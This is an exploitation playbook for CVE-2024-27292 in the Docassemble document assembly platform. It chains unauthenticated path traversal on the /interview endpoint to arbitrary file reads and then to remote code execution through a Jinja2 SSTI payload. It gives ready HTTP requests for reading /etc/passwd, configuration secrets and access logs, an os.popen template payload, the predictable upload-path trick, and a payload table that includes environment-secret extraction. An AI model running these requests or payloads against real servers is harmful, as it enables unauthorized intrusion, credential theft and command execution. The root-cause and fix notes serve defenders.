# YAML Interview Path Traversal to Jinja2 SSTI RCE (Document Assembly Platform)

CVE: CVE-2024-27292

## Overview

Critical unauth path traversal in Docassemble (Python/Flask doc assembly) → arbitrary file read + chain to Jinja2 SSTI RCE.

`/interview` accepts user-controlled `i` param (or base64-encoded `state`) specifying YAML path. Passed through `interview_source_from_string()` and `get_interview()` without validation → `open(self.filepath, 'r')` reads contents, surfaces in error response. `update()` checks if content starts with `# use jinja` — if so, renders as Jinja2 → direct SSTI from within traversal path.

## Indicators of Vulnerability

- App exposes `/interview` accepting `i` or `state` query param
- Docassemble <1.4.97
- `/interview?i=docassemble.base:data/questions/default-interview.yml` in URLs
- Errors reflecting partial file contents on invalid YAML path

## Exploitation Methodology

### Step 1: Confirm Path Traversal via Unauth File Read

```
GET /interview?i=/etc/hostname HTTP/1.1
Host: target.example.com
```

Base64 `state` param (bypasses naive string filters):
```
GET /interview?state=L2V0Yy9wYXNzd2Q= HTTP/1.1
Host: target.example.com
# state decodes to: /etc/passwd
```

### Step 2: Read Sensitive Configs

```
GET /interview?i=/usr/share/docassemble/config/config.yml HTTP/1.1
Host: target.example.com
# Flask secret keys, OAuth creds, cloud storage, API tokens
```

### Step 3: Extract Credentials from Access Logs

```
GET /interview?i=/usr/share/docassemble/log/access.log HTTP/1.1
Host: target.example.com
```

### Step 4: Escalate to RCE via File Upload + Traversal + Jinja2 SSTI

1. Upload SSTI payload (`# use jinja` magic comment required for `update()` template rendering):
```
# use jinja
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

2. Uploads stored at predictable path:
```
/usr/share/docassemble/files/000/000/000/<hex-id>/file.<ext>
```
Decimal upload ID visible in `/uploadedfile/<decimal-id>/` URL → convert to hex.

3. Use traversal to force Jinja2 render:
```
GET /interview?i=/usr/share/docassemble/files/000/000/000/008/file.payload HTTP/1.1
Host: target.example.com
```

## Example Requests

**LFI confirmation:**
```
GET /interview?i=/etc/passwd HTTP/1.1
# Server returns Docassemble error page with /etc/passwd contents in exception trace
```

**SSTI trigger (post-upload):**
```
GET /interview?i=/usr/share/docassemble/files/000/000/000/008/file.payload HTTP/1.1
# Response: command output (uid=...) rendered inline in error page
```

## SSTI Verification Payloads

| Goal | Payload |
|---|---|
| Confirm execution | `os.popen('id').read()` |
| Hostname | `os.popen('hostname').read()` |
| Network discovery | `os.popen('ip addr').read()` |
| Secret exfil | `os.popen('env').read()` |

## Key Takeaways

- Root cause: no path sanitization in `interview_source_from_string()` — accepts arbitrary FS paths from unauth `i`/`state`
- `# use jinja` magic comment in `update()` = LFI→SSTI pivot. Any attacker-controlled file starting with this rendered as Jinja2.
- Base64 `state` param = equivalent traversal vector; bypasses signature detections targeting `i`
- Upload path predictability makes SSTI reliable
- Fixed in Docassemble 1.4.97+.
